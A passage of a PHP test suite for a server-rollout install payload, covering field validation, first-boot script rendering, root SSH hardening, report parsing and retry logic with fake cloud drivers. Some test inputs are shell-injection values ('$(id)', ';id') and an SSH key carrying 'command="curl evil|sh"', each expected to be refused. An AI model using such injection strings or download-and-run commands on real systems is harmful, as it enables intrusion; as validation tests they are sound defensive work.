<?php
/** @joinery-test
 * name: site_rollout_payload
 * tier: db
 * env: any
 * needs: [site-data]
 * timeout: 180
 *
 * The site payload (specs/server_rollouts.md D9, WP5): a server this
 * management node makes for a site installs itself from its first boot.
 *
 *   fields     every install option from the provision, checked before
 *              anything is made: each shape's agent names, port, mail and
 *              services options, a copy's source, an encrypted data root
 *   script     renders for every shape and parses; fetches the release by
 *              hash and the admin password once; never keeps root SSH login,
 *              and closes root password login before it reports; writes root
 *              keys (run for real against a scratch directory)
 *   report     the lines the installer printed the agents' keys and the port
 *              on (run for real against a sample log), read by the one parser
 *   complete   the node leaves installing, takes its port, the provision its
 *              agents' keys; refused while the node is not made yet
 *   runner     a feature that makes the server itself hands it the first boot
 *              and the server; the payload's own driver is asked
 *   retry      a re-image with a new run where the driver can, a new server
 *              where it cannot
 *   Hetzner    a script and a console password travel together
 *
 * Rows are fixtures removed at teardown.
 *
 * @version 1.2 - its rows are named by harness_fixture_name(), so another run leaves them alone while this one lives
 * @version 1.1 - review round 2: retry only a failed install, a refused re-image keeps the console password, a release
 *                not served yet, a pass that stopped part-way, a refused boot poll, a quiet install still reports
 * @version 1.0
 */
require_once(__DIR__ . '/../../../tests/lib/harness.php');
harness_boot();
// The core Advance server rollouts task would move this suite's live runs.
harness_hold_task_passes();

$db = DbConnector::get_instance()->get_db_link();
$suffix = bin2hex(random_bytes(3));
SiteRolloutPayload::$release_pin = function (string $stream, string $version) {
	return array('https://releases.example/static_files/joinery-core-' . ($version ?: '0.0.1') . '.tar.gz', str_repeat('5e', 32));
};
harness_defer(function () { SiteRolloutPayload::$release_pin = null; });
harness_defer(function () use ($db, $suffix) {
	$db->prepare("DELETE FROM sro_server_rollouts WHERE sro_payload = 'site' AND sro_subject LIKE ?")
		->execute(array('%-' . $suffix . '.example.com'));
});

/** A provider that makes and re-images one server, recording what it was asked. */
class SrpFakeDriver implements CloudComputeProvider, CloudInstanceTypes, CloudRebuildFirstBoot {
	public $created = array();
	public $rebuilt = array();
	public $deleted = array();
	public function createInstance(array $opts): array {
		$this->created[] = $opts;
		return array('id' => 'srp-1', 'status' => 'provisioning', 'ip' => '198.51.100.71', 'ipv6' => '');
	}
	public function getInstance(string $id): array {
		return array('id' => $id, 'status' => 'running', 'ip' => '198.51.100.71', 'ipv6' => '', 'region' => 'test-east');
	}
	public function rebuildInstance(string $id, array $opts): array {
		$this->rebuilt[] = array($id, $opts);
		return array('id' => $id, 'status' => 'rebuilding', 'ip' => '198.51.100.71');
	}
	public function deleteInstance(string $id): void { $this->deleted[] = $id; }
	public function shutdownInstance(string $id): void {}
	public function bootInstance(string $id): void {}
	public function getTransfer(): array { return array('used_gb' => 0.0, 'quota_gb' => 0.0, 'billable_gb' => 0.0); }
	public function setReverseDns(string $id, string $ip, string $hostname): array { return array(); }
	public function instanceTypes(string $region = ''): array { return array(array('id' => 'small', 'memory_mb' => 1024, 'disk_mb' => 25600)); }
	public function defaultRegion(): string { return 'test-east'; }
	public function defaultInstanceType(string $region = ''): string { return 'small'; }
	public function defaultImage(): string { return 'test/ubuntu-26.04'; }
}

/** A provider with no re-image that carries a first boot (as Hetzner). */
class SrpPlainDriver implements CloudComputeProvider {
	public $deleted = array();
	public function createInstance(array $opts): array { return array(); }
	public function getInstance(string $id): array { return array('id' => $id, 'status' => 'running', 'ip' => '198.51.100.72'); }
	public function rebuildInstance(string $id, array $opts): array { throw new CloudComputeException('not used'); }
	public function deleteInstance(string $id): void { $this->deleted[] = $id; }
	public function shutdownInstance(string $id): void {}
	public function bootInstance(string $id): void {}
	public function getTransfer(): array { return array('used_gb' => 0.0, 'quota_gb' => 0.0, 'billable_gb' => 0.0); }
	public function setReverseDns(string $id, string $ip, string $hostname): array { return array(); }
}

/** A provider that cannot re-image with a first boot but keeps a server's addresses for the next (as Hetzner). */
class SrpCarryDriver implements CloudComputeProvider, CloudInstanceTypes, CloudAddressCarryOver {
	public $created = array();
	public $deleted = array();
	public $kept = array();
	public $let_go = array();
	public function createInstance(array $opts): array {
		$this->created[] = $opts;
		return array('id' => 'srp-c2', 'status' => 'initializing', 'ip' => '198.51.100.74', 'ipv6' => '2001:db8:74::1');
	}
	public function getInstance(string $id): array { return array('id' => $id, 'status' => 'running', 'ip' => '198.51.100.74'); }
	public function rebuildInstance(string $id, array $opts): array { throw new CloudComputeException('not used'); }
	public function deleteInstance(string $id): void { $this->deleted[] = $id; }
	public function shutdownInstance(string $id): void {}
	public function bootInstance(string $id): void {}
	public function getTransfer(): array { return array('used_gb' => 0.0, 'quota_gb' => 0.0, 'billable_gb' => 0.0); }
	public function setReverseDns(string $id, string $ip, string $hostname): array { return array(); }
	public function instanceTypes(string $region = ''): array { return array(array('id' => 'small', 'memory_mb' => 1024, 'disk_mb' => 25600)); }
	public function defaultRegion(): string { return 'test-east'; }
	public function defaultInstanceType(string $region = ''): string { return 'small'; }
	public function defaultImage(): string { return 'test/ubuntu-26.04'; }
	public function keepAddresses(string $instance_id): array { $this->kept[] = $instance_id; return array('741', '742'); }
	public function letGoOfAddresses(array $ids): void { $this->let_go[] = $ids; }
}

/** The provision pipeline with its driver handed in. */
class SrpProvision extends ProvisionCustomerCloud {
	public static $driver;
	protected function resolve_driver($provision): array {
		return array('driver' => self::$driver, 'reason' => '', 'park' => false);
	}
}

/** Its steps, one at a time, with no mail sent. */
class SrpPipeline extends SrpProvision {
	public function ready($p) { return $this->handle_ready($p); }
	public function booting($p) { return $this->handle_booting($p); }
	protected function alert_and_fail($provision, $reason) { $provision->fail($reason); }
	protected function notify_ops(string $subject, string $body): void {}
}

/** A provision fixture; saved unless $save is false. */
function srp_provision(string $tag, array $values = array(), bool $save = true): CustomerCloudProvision {
	global $suffix;
	$p = new CustomerCloudProvision(NULL);
	foreach (array_replace(array('cvp_origin' => 'admin', 'cvp_usr_user_id' => 990000 + random_int(0, 9999),
		'cvp_domain' => 'srp-' . $tag . '-' . $suffix . '.example.com', 'cvp_slug' => 'srp-' . $tag . '-' . $suffix,
		'cvp_sitename' => 'srp' . $tag . $suffix, 'cvp_install_mode' => 'fresh', 'cvp_docker_mode' => 'docker',
		'cvp_hosting_mode' => 'customer', 'cvp_provider' => 'linode', 'cvp_status' => 'ready'), $values) as $k => $v) {
		$p->set($k, $v);
	}
	if ($save) {
		$p->save();
		$p->load();
		harness_register_row('cvp_customer_cloud_provisions', 'cvp_customer_cloud_provision_id', (int)$p->key);
	}
	return $p;
}

function srp_node(string $tag, array $values = array()): ManagedNode {
	global $suffix;
	$n = new ManagedNode(NULL);
	$n->set('mgn_name', harness_fixture_name('site payload ' . $tag . ' ' . $suffix));
	$n->set('mgn_slug', 'srp-node-' . $tag . '-' . $suffix);
	$n->set('mgn_host', '198.51.100.71');
	$n->set('mgn_uptime_enabled', false);
	foreach ($values as $k => $v) {
		$n->set($k, $v);
	}
	$n->save();
	$n->load();
	harness_register_row('mgn_managed_nodes', 'mgn_managed_node_id', (int)$n->key);
	return $n;
}

// ---------------------------------------------------------------------------
section('The payload is registered');
check(RolloutPayloadRegistry::get('site') instanceof SiteRolloutPayload, 'the site key resolves to the site payload');

// ---------------------------------------------------------------------------
section('The fields: every install option, from the provision');

$docker = SiteRolloutPayload::fields(srp_provision('dock', array('cvp_port' => 8123), false), false);
check($docker['SHAPE'] === 'docker' && $docker['MODE'] === 'fresh' && $docker['SITENAME'] === 'srpdock' . $suffix,
	'a fresh site in a container, by its site name');
check($docker['HOST_AGENT_NAME'] === 'srpdock' . $suffix . '-host' && $docker['PORT'] === '8123',
	'its host agent is named for the pending list, and its port is the provision\'s');
check(strpos($docker['MANAGEMENT_NODE'], 'https://') === 0 && strpos($docker['STREAM_URL'], 'https://') === 0,
	'its agents join this management node, and it takes its release from the stream');
check($docker['RELEASE_SHA256'] === str_repeat('5e', 32), 'the release is pinned by hash');
check(!array_key_exists('BETA_ROOT_ACCESS', $docker), 'no field offers emergency root access');

$bare = SiteRolloutPayload::fields(srp_provision('bare', array('cvp_install_mode' => 'bare', 'cvp_buyer_email' => 'a@example.com'), false), true);
check($bare['HOST_AGENT_NAME'] === 'srpbare' . $suffix && $bare['PORT'] === '' && $bare['ADMIN_EMAIL'] === '' && $bare['ADMIN_PASSWORD_FETCH'] === '',
	'a bare host: its agent takes the site name, no port, no admin account, no password');
$starter = SiteRolloutPayload::fields(srp_provision('start', array('cvp_install_mode' => 'bare', 'cvp_starter_host' => true), false), false);
check($starter['STARTER_HOST'] === '1' && $bare['STARTER_HOST'] === '', 'a Starter host is told so; a plain bare host is not');
$metal = SiteRolloutPayload::fields(srp_provision('metal', array('cvp_docker_mode' => 'bare-metal', 'cvp_buyer_email' => 'Me@Example.com'), false), true);
check($metal['ADMIN_EMAIL'] === 'me@example.com' && $metal['ADMIN_PASSWORD_FETCH'] === '1' && $metal['PORT'] === '',
	'a fresh bare-metal site: the buyer\'s account, its password fetched once, no port');
check($metal['MAIL_HOSTNAME'] === 'srp-metal-' . $suffix . '.example.com', 'and it receives mail at its own domain');

foreach (array(
	'a shell site name'      => array('cvp_sitename' => '$(id)'),
	'an uppercase site name' => array('cvp_sitename' => 'MySite'),
	'a one-letter site name' => array('cvp_sitename' => 'a'),
	'a site name with a hyphen, as a node slug has' => array('cvp_sitename' => 'my-site'),
	'a site name too long for its database account' => array('cvp_sitename' => str_repeat('s', 42)),
	'a shell domain'         => array('cvp_domain' => 'x.example.com;id'),
	'no domain'              => array('cvp_domain' => ''),
	'an unknown shape'       => array('cvp_docker_mode' => 'kvm'),
	'a bare bare-metal'      => array('cvp_install_mode' => 'bare', 'cvp_docker_mode' => 'bare-metal'),
	'an unknown mode'        => array('cvp_install_mode' => 'restore'),
	'an address with a quote'=> array('cvp_buyer_email' => 'a"b@example.com'),
) as $why => $over) {
	$threw = false;
	try { SiteRolloutPayload::fields(srp_provision('bad', $over, false), false); } catch (Exception $e) { $threw = true; }
	check($threw, 'refused: ' . $why);
}

// ---------------------------------------------------------------------------
section('The script: renders for every shape, and parses');

$template = SiteRolloutPayload::templatePath();
$runner_fields = array('PLANE' => 'https://plane.example.com', 'RUN_ID' => '123', 'RUN_TOKEN' => str_repeat('a', 64));
foreach (array('docker' => $docker, 'bare' => $bare, 'starter' => $starter, 'metal' => $metal) as $shape => $f) {
	$rendered = FirstBootScript::render($template, FirstBootScript::normalise($f) + $runner_fields);
	check(preg_match('/__[A-Z][A-Z0-9_]*__/', $rendered) === 0, $shape . ': every placeholder is written in');
	$path = harness_scratch_dir() . '/site_first_boot_' . $shape . '.sh';
	file_put_contents($path, $rendered);
	exec('bash -n ' . escapeshellarg($path) . ' 2>&1', $out, $rc);
	check($rc === 0, $shape . ': the rendered script parses', implode("\n", $out));
}
$udf = FirstBootScript::withFieldsHeader($template, array_keys(FirstBootScript::normalise($docker) + $runner_fields));
$path = harness_scratch_dir() . '/site_first_boot_udf.sh';
file_put_contents($path, $udf);
exec('bash -n ' . escapeshellarg($path) . ' 2>&1', $out, $rc);
check($rc === 0 && strpos($udf, '# <UDF name="RECOVERY_PUBLIC_KEY"') !== false, 'the StackScript form parses and declares every field');

$script = (string)file_get_contents($template);
check(strpos($script, '--keep-root-login') === false, 'no install keeps root SSH login');
check(strpos($script, 'sha256sum -c') !== false && strpos($script, 'RELEASE_SHA256') !== false, 'the release is checked against its pinned hash');
check(preg_match('/if \[\[ "\$\{ADMIN_PASSWORD_FETCH\}" == "1" \]\]; then\n(?:[^\n]*\n){1,3}[^\n]*rollout\/secret/', $script) === 1
	&& substr_count($script, 'rollout/secret?run=') === 1,
	'the admin password is fetched only when the site is to have one');
$drop = strpos($script, 'PermitRootLogin ${LOGIN}');
$fetch = strpos($script, 'say "fetching the release"');
$verify = strpos($script, 'sshd -T');
$report = strpos($script, '/api/v1/rollout/born');
check($drop !== false && $fetch !== false && $drop < $fetch && strpos($script, "'PasswordAuthentication no'") !== false,
	'root password login over SSH is closed before anything else runs, so a boot that stops early leaves it closed');
check($verify !== false && $report !== false && $fetch < $verify && $verify < $report,
	'and checked again after the install, before the report');
check(strpos($script, '/api/v1/rollout/failed') !== false && strpos($script, 'tail -c 16384 "${LOG}"') !== false,
	'a boot that stops posts the end of its log');
check(strpos($script, 'for wait in 10 20 30 60 60 120 120 180 0') !== false,
	'the report is sent again for about ten minutes, while the node is not made yet');
check(filesize($template) < SiteRolloutPayload::SCRIPT_MAX, 'the script stays under its share of a provider\'s first-boot limit', (string)filesize($template));
$worst = (int)ceil((SiteRolloutPayload::SCRIPT_MAX + SiteRolloutPayload::FIELDS_MAX) * 4 / 3) + 1024;
check($worst < 32768, 'the largest script and fields, base64 in Hetzner\'s cloud-config, fit its 32 KiB', (string)$worst);
$many = array();
for ($i = 0; $i < 60; $i++) {
	$many[] = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI' . substr(base64_encode(random_bytes(40)), 0, 43) . ' key' . $i . '@host';
}
$threw = '';
try { SiteRolloutPayload::fields(srp_provision('keys', array('cvp_root_ssh_keys' => implode("\n", $many)), false), false); }
catch (InvalidArgumentException $e) { $threw = $e->getMessage(); }
check(strpos($threw, 'root SSH keys') !== false, 'too many root keys for a first boot are refused, naming the cause, before anything is made (review N1)', $threw);

// ---------------------------------------------------------------------------
section('Root keys: written to root, each once, the last one too');

$keys_block = substr($script, strpos($script, 'if [[ -n "${ROOT_KEYS}" ]]; then'));
$keys_block = substr($keys_block, 0, strpos($keys_block, "\nfi\n") + 4);
$ed = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPyy+kqQ21YuiI+qWRCicmjdsq8hkABB6c3m50p31z4N owner@laptop';
$second = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHwB9w1bqf0m2YbqyS9W3E8lXk8zqNnS2P1ZgXo9oJ3x second@host';
$run_keys = function (string $text) use ($keys_block) {
	$dir = harness_scratch_dir() . '/root_ssh_' . bin2hex(random_bytes(4));
	$lines = JobCommandBuilder::root_key_lines($text);
	$b64 = $lines ? base64_encode(implode("\n", $lines) . "\n") : '';
	$script = "set -euo pipefail\nsay() { :; }\nROOT_KEYS=" . escapeshellarg($b64) . "\n" . str_replace('/root/.ssh', $dir, $keys_block);
	exec('bash -c ' . escapeshellarg($script) . ' 2>&1', $out, $rc);
	$written = is_file($dir . '/authorized_keys') ? file($dir . '/authorized_keys', FILE_IGNORE_NEW_LINES) : array();
	return array($rc, $written);
};
check($run_keys($ed) === array(0, array($ed)), 'one key is written');
check($run_keys($ed . "\n" . $second) === array(0, array($ed, $second)), 'two keys are both written');
check($run_keys($ed . "\n" . $ed) === array(0, array($ed)), 'a key given twice is written once');
check($run_keys('command="curl evil|sh" ' . $ed) === array(0, array()), 'a key with options is never put on root');

// ---------------------------------------------------------------------------
section('The report: the lines the keys and the port were printed on');

$report_cmd = substr($script, strpos($script, 'REPORT="$(sed '));
$report_cmd = substr($report_cmd, 0, strpos($report_cmd, "\nsay \"reporting in"));
$log = harness_scratch_dir() . '/first_boot_sample.log';
file_put_contents($log, "first-boot: installing\n\e[32mAsked https://plane.example.com to adopt this machine as \"srpdock{$suffix}-host\".\e[0m\n"
	. "  Key fingerprint:  0123456789abcdef\nnoise line\nCONTAINER_PORT=8124\r\nSITE_AGENT_KEY=fedcba9876543210\nmore noise\n");
$sh = "LOG=" . escapeshellarg($log) . "\nRUN_ID=55\nPUBLIC_IP=198.51.100.71\nDOMAIN=srp.example.com\n" . $report_cmd . "\nprintf '%s' \"\$REPORT\"\n";
exec('bash -c ' . escapeshellarg($sh) . ' 2>&1', $out, $rc);
$posted = json_decode(implode("\n", array_slice($out, -1)), true);
$lines = (string)($posted['report']['install_lines'] ?? '');
check($rc === 0 && ($posted['report']['run_id'] ?? '') === '55' && ($posted['report']['public_ip'] ?? '') === '198.51.100.71',
	'the report names its run and the address it comes from', implode("\n", $out));
check(strpos($lines, 'noise') === false && strpos($lines, 'Key fingerprint:  0123456789abcdef') !== false
	&& strpos($lines, "\e[") === false && strpos($lines, "\r") === false,
	'it carries only the key and port lines, colour codes and carriage returns removed', $lines);
$quiet = harness_scratch_dir() . '/first_boot_quiet.log';
file_put_contents($quiet, "first-boot: installing\nINSTALL_SUCCESS\n");
$sh = "set -euo pipefail\nLOG=" . escapeshellarg($quiet) . "\nRUN_ID=56\nPUBLIC_IP=198.51.100.71\nDOMAIN=srp.example.com\n" . $report_cmd
	. "\nprintf '%s' \"\$REPORT\"\n";
$out = array();
exec('bash -c ' . escapeshellarg($sh) . ' 2>&1', $out, $rc);
$posted = json_decode(implode("\n", array_slice($out, -1)), true);
check($rc === 0 && ($posted['report']['run_id'] ?? '') === '56' && ($posted['report']['install_lines'] ?? null) === '',
	'an install that printed no key or port line still reports in, under the script\'s own set -e', implode("\n", $out));
$ip_cmd = substr($script, strpos($script, 'PUBLIC_IP="$('));
$ip_cmd = substr($ip_cmd, 0, strpos($ip_cmd, "\n"));
$out = array();
exec('bash -c ' . escapeshellarg("set -euo pipefail\nip() { return 2; }\n" . $ip_cmd . "\necho reached") . ' 2>&1', $out, $rc);
check($rc === 0 && end($out) === 'reached', 'an address lookup that fails falls through to the next way of asking', implode("\n", $out));

// ---------------------------------------------------------------------------
section('complete(): the node, its port and its agents\' keys');

$node = srp_node('done', array('mgn_install_state' => 'installing', 'mgn_port' => 8123, 'mgn_web_root' => '/var/www/html/x/public_html'));
$prov = srp_provision('dock', array('cvp_port' => 8123, 'cvp_status' => 'installing', 'cvp_instance_id' => 'srp-1',
	'cvp_instance_ip' => '198.51.100.71'));
$run = SiteRolloutPayload::openRun($prov, null);
harness_register_model('ServerRollout', $run->key);
$payload = new SiteRolloutPayload();
$refused = '';
try { $payload->complete($run, array('install_lines' => $lines)); } catch (RolloutRefused $e) { $refused = $e->getMessage(); }
check(strpos($refused, 'report again') !== false, 'refused, for the server to report again, while the node is not made yet', $refused);
$prov->set('cvp_mgn_managed_node_id', (int)$node->key);
$prov->save();
$payload->verifyReport($run, array('install_lines' => $lines), '');
$payload->complete($run, array('install_lines' => $lines));
$node->load();
$prov->load();
check($node->get('mgn_install_state') === null && $node->get('mgn_ssl_state') === 'pending', 'the node leaves installing and awaits its certificate');
check((int)$node->get('mgn_port') === 8124, 'it takes the port the container publishes');
check($prov->get('cvp_expected_host_key') === '0123456789abcdef' && $prov->get('cvp_expected_site_key') === 'fedcba9876543210',
	'the agents\' keys are kept for their admission');
$threw = false;
try { $payload->verifyReport($run, array('install_lines' => str_repeat('x', 9000)), ''); } catch (RolloutRefused $e) { $threw = true; }
check($threw, 'a report with more than the lines the script sends is refused');
check(SiteRolloutPayload::installEnded((int)$node->key) === '', 'the install has not ended while its run is live');
$db->prepare("UPDATE sro_server_rollouts SET sro_status = 'done', sro_done_time = '2026-12-01 10:00:00' WHERE sro_server_rollout_id = ?")
	->execute(array((int)$run->key));
check(strpos(SiteRolloutPayload::installEnded((int)$node->key), '2026-12-01 10:00:00') === 0, 'and ends when its run is done');

// ---------------------------------------------------------------------------
section('The runner: the feature makes the server, the run takes it from there');

SrpProvision::$driver = new SrpFakeDriver();
$fprov = srp_provision('feat');
$frun = SiteRolloutPayload::openRun($fprov, 'Jy-first-password');
harness_register_model('ServerRollout', $frun->key);
check($frun->holdsSecret(), 'the first admin password waits on the run, sealed');
$runner = new ServerRolloutRunner();
$opts = $runner->firstBootOptionsFor($frun, SrpProvision::$driver, 'test-east');
check(strpos((string)($opts['user_data'] ?? ''), 'RUN_ID="${RUN_ID:-' . (int)$frun->key . '}"') !== false
	&& strpos((string)$opts['user_data'], 'Jy-first-password') === false,
	'the create is handed the rendered first boot, which carries no password');
check($runner->attachServer($frun, array('id' => 'srp-1', 'ip' => '198.51.100.71', 'ipv6' => '')) && (string)$frun->get('sro_status') === 'booting',
	'the server is attached and the run boots');
$threw = false;
try { $runner->firstBootOptionsFor($frun, SrpProvision::$driver, 'test-east'); } catch (RuntimeException $e) { $threw = true; }
check($threw, 'a run already given its server is not given another first boot');
$frun->set('sro_fields', json_encode(array('provision_id' => 0)));
$frun->save();
$threw = '';
try { $runner->driverFor($frun); } catch (CloudComputeException $e) { $threw = $e->getMessage(); }
check(strpos($threw, 'gone') !== false, 'the runner asks the payload for its driver, which names a provision that is gone', $threw);

// ---------------------------------------------------------------------------
section('Retry Install: a re-image with a new run, or a new server');

$rnode = srp_node('retry', array('mgn_install_state' => null, 'mgn_agent_public_key' => base64_encode(str_repeat('k', 32))));
$rprov = srp_provision('retry', array('cvp_status' => 'done', 'cvp_instance_id' => 'srp-9', 'cvp_instance_ip' => '198.51.100.71',
	'cvp_mgn_managed_node_id' => (int)$rnode->key, 'cvp_buyer_email' => 'buyer@example.com',
	'cvp_expected_site_key' => 'fedcba9876543210'));
$first = SiteRolloutPayload::openRun($rprov, null);
harness_register_model('ServerRollout', $first->key);
$db->prepare("UPDATE sro_server_rollouts SET sro_status = 'done', sro_done_time = now() WHERE sro_server_rollout_id = ?")
	->execute(array((int)$first->key));
$rprov->load();
SrpProvision::$driver = new SrpFakeDriver();
$threw = '';
try { SrpProvision::retry_install($rprov, 0); } catch (Exception $e) { $threw = $e->getMessage(); }
check(strpos($threw, 'Only a failed install') !== false && SrpProvision::$driver->rebuilt === array() && SrpProvision::$driver->deleted === array(),
	'a healthy site is never retried: a retry erases its server (review B1)', $threw);
$rnode->set('mgn_install_state', 'install_failed');
$rnode->save();
$threw = '';
try { SrpProvision::retry_install($rprov, 0); } catch (Exception $e) { $threw = $e->getMessage(); }
check(strpos($threw, 'Only a failed install') !== false && SrpProvision::$driver->rebuilt === array(),
	'nor one whose node says failed while its provision does not', $threw);
$rprov->set('cvp_status', 'failed');
$rprov->save();

// A re-image the provider refuses leaves the server as it was.
class SrpRefusingDriver extends SrpFakeDriver {
	public function rebuildInstance(string $id, array $opts): array { throw new CloudComputeException('rebuild refused', 400); }
}
SrpProvision::$driver = new SrpRefusingDriver();
$threw = '';
try { SrpProvision::retry_install($rprov, 0); } catch (Exception $e) { $threw = $e->getMessage(); }
$rprov->load();
$refused_run = SiteRolloutPayload::runOf($rprov);
harness_register_model('ServerRollout', $refused_run->key);
check(strpos($threw, 'It is as it was.') !== false && strpos($threw, 'password') === false && $rprov->get('cvp_status') === 'failed',
	'a refused re-image says the server is as it was, and names no password', $threw);
check((string)$refused_run->get('sro_status') === 'failed', 'and its run ends');

SrpProvision::$driver = new SrpFakeDriver();
$said = SrpProvision::retry_install($rprov, 0);
$rprov->load();
$rnode->load();
$again = SiteRolloutPayload::runOf($rprov);
harness_register_model('ServerRollout', $again->key);
check(count(SrpProvision::$driver->rebuilt) === 1 && SrpProvision::$driver->rebuilt[0][0] === 'srp-9', 'the same server is re-imaged', $said);
$rebuild_opts = SrpProvision::$driver->rebuilt[0][1];
check(strpos((string)($rebuild_opts['user_data'] ?? ''), 'site_first_boot.sh') !== false && !array_key_exists('root_pass', $rebuild_opts),
	'with a new first boot, and no root password handed over: the driver makes its own and forgets it');
foreach (array('cvp_root_pass_sealed', 'cvp_install_password', 'cvp_root_pass_vault_sealed', 'cvp_root_access_offered') as $gone_column) {
	check(!isset(CustomerCloudProvision::$field_specifications[$gone_column]), 'the provision has no ' . $gone_column . ' column to hold one');
}
check((int)$again->key !== (int)$first->key && (string)$again->get('sro_status') === 'booting' && $again->holdsSecret(),
	'a new run boots, handing over the buyer\'s first password again');
check($rprov->get('cvp_status') === 'installing' && $rnode->get('mgn_install_state') === 'installing', 'the site is installing again');
check(trim((string)$rnode->get('mgn_agent_public_key')) === '' && $rprov->get('cvp_expected_site_key') === null,
	'the failed server\'s agent is forgotten: the re-imaged one joins with a new key');
$threw = '';
try { SrpProvision::retry_install($rprov, 0); } catch (Exception $e) { $threw = $e->getMessage(); }
check(strpos($threw, 'still installing') !== false, 'a second retry while it installs is refused', $threw);

$again->failIfLive('stopped again');
$rprov->load();
$rprov->set('cvp_status', 'failed');
$rprov->save();
$rnode->set('mgn_install_state', 'install_failed');
$rnode->save();
// The failed server's own host agent, and the placement record at its address.
$hnode = srp_node('retryhost', array('mgn_agent_public_key' => base64_encode(str_repeat('h', 32))));
$place = new ManagedHost(NULL);
$place->set('mgh_slug', 'srp-place-' . $suffix);
$place->set('mgh_name', '198.51.100.71');
$place->set('mgh_host', '198.51.100.71');
$place->set('mgh_mgn_managed_node_id', (int)$hnode->key);
$place->save();
$place->load();
harness_register_row('mgh_managed_hosts', 'mgh_managed_host_id', (int)$place->key);
$rnode->set('mgn_mgh_managed_host_id', (int)$place->key);
$rnode->save();
SrpProvision::$driver = new SrpPlainDriver();
$said = SrpProvision::retry_install($rprov, 0);
$rprov->load();
check(SrpProvision::$driver->deleted === array('srp-9') && $rprov->get('cvp_status') === 'ready'
	&& trim((string)$rprov->get('cvp_instance_id')) === '', 'a provider that cannot re-image with a first boot: the server is deleted and made again', $said);
check(strpos($said, 'address is new') !== false, 'and the operator is told its address changes');
$place->load();
$hnode->load();
$rnode->load();
check($place->get('mgh_delete_time') && $hnode->get('mgn_delete_time') && !$rnode->get('mgn_mgh_managed_host_id'),
	'the deleted server\'s host node and placement record go with it; the site node is placed again at its new address');

// A domain this node registered, already pointing at the failed server.
if (class_exists('RegisteredDomain')) {
	$rnode->set('mgn_install_state', 'install_failed');
	$rnode->save();
	$hprov = srp_provision('held', array('cvp_status' => 'failed', 'cvp_instance_id' => 'srp-7', 'cvp_instance_ip' => '198.51.100.73',
		'cvp_mgn_managed_node_id' => (int)$rnode->key));
	$rdm = new RegisteredDomain(NULL);
	$rdm->set('rdm_domain', 'srp-held-' . $suffix . '.example.com');
	$rdm->set('rdm_usr_user_id', 1);
	$rdm->set('rdm_mgn_managed_node_id', (int)$rnode->key);
	$rdm->set('rdm_status', 'registered');
	$rdm->set('rdm_dns_bootstrap_time', gmdate('Y-m-d H:i:s'));
	$rdm->save();
	$rdm->load();
	harness_register_row('rdm_registered_domains', 'rdm_registered_domain_id', (int)$rdm->key);
	SrpProvision::$driver = new SrpPlainDriver();
	$threw = '';
	try { SrpProvision::retry_install($hprov, 0); } catch (Exception $e) { $threw = $e->getMessage(); }
	check(strpos($threw, 'already points at the failed one') !== false && SrpProvision::$driver->deleted === array(),
		'a retry that would move a published registered domain\'s address is refused, nothing touched', $threw);

	// Where the provider keeps the address, the domain stays right and the retry goes ahead.
	SrpProvision::$driver = new SrpCarryDriver();
	$said = SrpProvision::retry_install($hprov, 0);
	$hprov->load();
	check(SrpProvision::$driver->kept === array('srp-7') && SrpProvision::$driver->deleted === array('srp-7')
		&& $hprov->get('cvp_kept_address_ids') === '741,742' && $hprov->get('cvp_instance_ip') === '198.51.100.73'
		&& trim((string)$hprov->get('cvp_instance_id')) === '' && $hprov->get('cvp_status') === 'ready',
		'a provider that keeps addresses: kept, then the server deleted; the site keeps its address (Q-WP5-1)', $said);
	check(strpos($said, 'same address') !== false, 'and the operator is told the address stays');

	// The next pass makes the new server with them.
	$cnode = new ManagedNode((int)$hprov->get('cvp_mgn_managed_node_id'), TRUE);
	(new SrpPipeline())->ready($hprov);
	$hprov->load();
	$made = SrpProvision::$driver->created[0] ?? array();
	check(($made['kept_addresses'] ?? null) === array('741', '742') && $hprov->get('cvp_instance_id') === 'srp-c2'
		&& $hprov->get('cvp_kept_address_ids') === null && $hprov->get('cvp_status') === 'booting',
		'the next server is made with the kept addresses, and the row lets go of them', json_encode($made['kept_addresses'] ?? null));
	$crun = SiteRolloutPayload::runOf($hprov);
	if ($crun) {
		harness_register_model('ServerRollout', $crun->key);
	}

	// A create refused while the address is kept: the row waits, the address stays the site's.
	class SrpStillAssignedDriver extends SrpCarryDriver {
		public function createInstance(array $opts): array {
			$this->created[] = $opts;
			throw new CloudComputeException('Kept address 741 cannot be given to a new server (ipv4, on server 99).', 409);
		}
	}
	$wprov = srp_provision('wait', array('cvp_status' => 'ready', 'cvp_kept_address_ids' => '741,742', 'cvp_instance_ip' => '198.51.100.73',
		'cvp_mgn_managed_node_id' => (int)$rnode->key));
	SrpProvision::$driver = new SrpStillAssignedDriver();
	$moved = (new SrpPipeline())->ready($wprov);
	$wprov->load();
	check($moved === 0 && $wprov->get('cvp_status') === 'ready' && $wprov->get('cvp_kept_address_ids') === '741,742'
		&& SrpProvision::$driver->let_go === array() && strpos((string)$wprov->get('cvp_error'), 'Waiting (ready)') === 0,
		'a create refused while addresses are kept waits for the next pass; the address is never let go of (review B12)',
		$wprov->get('cvp_status') . ' / ' . $wprov->get('cvp_error'));
	$wrun = SiteRolloutPayload::runOf($wprov);
	if ($wrun) {
		harness_register_model('ServerRollout', $wrun->key);
	}

	// Failed with nothing made: Retry Install makes the server again at the kept address.
	$wprov->fail('a terminal refusal while waiting');
	$wprov->load();
	$rnode->set('mgn_install_state', 'install_failed');
	$rnode->save();
	$said = SrpProvision::retry_install($wprov, 0);
	$wprov->load();
	check($wprov->get('cvp_status') === 'ready' && $wprov->get('cvp_kept_address_ids') === '741,742' && strpos($said, 'same address') !== false,
		'a failed provision holding kept addresses and no server is retried: made again at the same address', $said);
	$nprov = srp_provision('nokeep', array('cvp_status' => 'failed', 'cvp_mgn_managed_node_id' => (int)$rnode->key));
	$rnode->set('mgn_install_state', 'install_failed');
	$rnode->save();
	$said = SrpProvision::retry_install($nprov, 0);
	$nprov->load();
	check($nprov->get('cvp_status') === 'ready' && strpos($said, 'new address') !== false,
		'one with no server and nothing kept is retried too, at a new address (review N4)', $said);

	// Removing the node lets go of them (its rows go with it, so nothing is saved to them).
	$lprov = srp_provision('letgo', array('cvp_status' => 'ready', 'cvp_kept_address_ids' => '751,752', 'cvp_instance_ip' => '198.51.100.75'));
	SrpProvision::$driver = new SrpCarryDriver();
	check(SrpProvision::let_go_of_kept_addresses($lprov, false) === '' && SrpProvision::$driver->let_go === array(array('751', '752'))
